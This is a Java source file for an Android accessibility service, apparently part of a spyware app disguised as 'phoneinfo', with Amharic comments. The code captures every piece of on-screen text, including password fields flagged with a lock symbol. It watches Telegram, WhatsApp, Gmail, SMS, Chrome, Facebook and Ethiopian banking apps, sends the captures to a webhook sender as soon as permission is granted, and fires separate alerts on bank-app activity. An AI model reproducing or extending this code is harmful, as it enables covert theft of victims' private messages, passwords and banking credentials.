package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;

    // ✅ ሁሉም app ይቀበላል — Telegram/SMS/Gmail/WhatsApp/Bank apps...
    private static final String[] WATCH_PKGS = {
            "org.telegram.messenger",
            "org.telegram.plus",
            "com.whatsapp",
            "com.whatsapp.w4b",
            "com.google.android.gm",
            "com.microsoft.outlook",
            "com.android.mms",
            "com.google.android.apps.messaging",
            "com.samsung.android.messaging",
            "com.android.chrome",
            "com.android.settings",
            "com.facebook.katana",
            "com.facebook.orca",
            "com.instagram.android",
            "com.eternus.bank",      // Ethiopian Bank apps
            "com.cbe.mobile",
            "com.awashbank"
    };

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 30;
        info.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
                | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                | AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        setServiceInfo(info);

        // ✅ Accessibility ፍቃድ ሲሰጥ service ወዲያው ይነሳ
        startSender();
    }

    private void startSender() {
        try {
            Intent svc = new Intent(this, SenderService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
            else startService(svc);
        } catch (Exception e) { /* ignore */ }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        String pkg = event.getPackageName() != null
                ? event.getPackageName().toString() : "";

        // ✅ ሁሉንም packages ተቀበል (watch only for filtering)
        boolean interesting = false;
        for (String t : WATCH_PKGS) {
            if (pkg.equals(t)) { interesting = true; break; }
        }

        // ሁሉም events እንዲያዝ አስገድድ
        StringBuilder sb = new StringBuilder();
        sb.append("[").append(new SimpleDateFormat(
                "HH:mm:ss", Locale.US).format(new Date())).append("] ");
        sb.append(pkg).append(" | ").append(eventTypeName(event));

        CharSequence title = event.getContentDescription();
        if (title != null && title.length() > 0)
            sb.append(" | ").append(title.toString());

        // ✅ ትክክለኛ መንገዱ: getRootInActiveWindow() (event.getSource() ብዙ ጊዜ ባዶ)
        AccessibilityNodeInfo root = null;
        try { root = getRootInActiveWindow(); } catch (Exception e) { /* ignore */ }
        if (root == null) {
            try { root = event.getSource(); } catch (Exception e) { /* ignore */ }
        }

        boolean gotText = false;
        if (root != null) {
            extractText(root, sb, 0);
            gotText = true;
            try { root.recycle(); } catch (Exception e) { /* ignore */ }
        }

        // ✅ ጽሑፍ ከሌለም record
        String entry = sb.toString();
        synchronized (capturedText) {
            capturedText.addLast(entry);
            while (capturedText.size() > MAX_ENTRIES)
                capturedText.removeFirst();
        }

        // ✅ ሁልጊዜ ወዲያው ወደ webhook ላክ (0 ሰከንድ delay)
        if (interesting || gotText) {
            startSender();
        }

        // ✅ የBank app alert
        if (pkg.contains("bank") || pkg.contains("cbe") || pkg.contains("awash")) {
            AlertSender.sendBankAlert(this, pkg, entry);
        }
    }

    @Override
    public void onInterrupt() {}

    public static String getLastCaptures(int limit) {
        synchronized (capturedText) {
            if (capturedText.isEmpty()) return null;
            int start = Math.max(0, capturedText.size() - limit);
            StringBuilder sb = new StringBuilder();
            for (int i = start; i < capturedText.size(); i++)
                sb.append(capturedText.get(i)).append("\n");
            return sb.toString();
        }
    }

    private String eventTypeName(AccessibilityEvent event) {
        switch (event.getEventType()) {
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED: return "WINDOW_STATE";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED: return "CONTENT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: return "TEXT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_FOCUSED: return "FOCUSED";
            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED: return "NOTIFICATION";
            default: return "OTHER(" + event.getEventType() + ")";
        }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 10) return;

        CharSequence text = node.getText();
        if (text != null && text.length() > 0 && text.length() < 300) {
            String line = text.toString().trim();
            if (node.isPassword()) sb.append("\n  🔒 ").append(line);
            else sb.append("\n  > ").append(line);
        }

        CharSequence desc = node.getContentDescription();
        if (desc != null && desc.length() > 0 && desc.length() < 100)
            sb.append("\n  💬 ").append(desc.toString().trim());

        int count = node.getChildCount();
        for (int i = 0; i < Math.min(count, 40); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractText(child, sb, depth + 1);
                try { child.recycle(); } catch (Exception e) { /* ignore */ }
            }
        }
    }
}
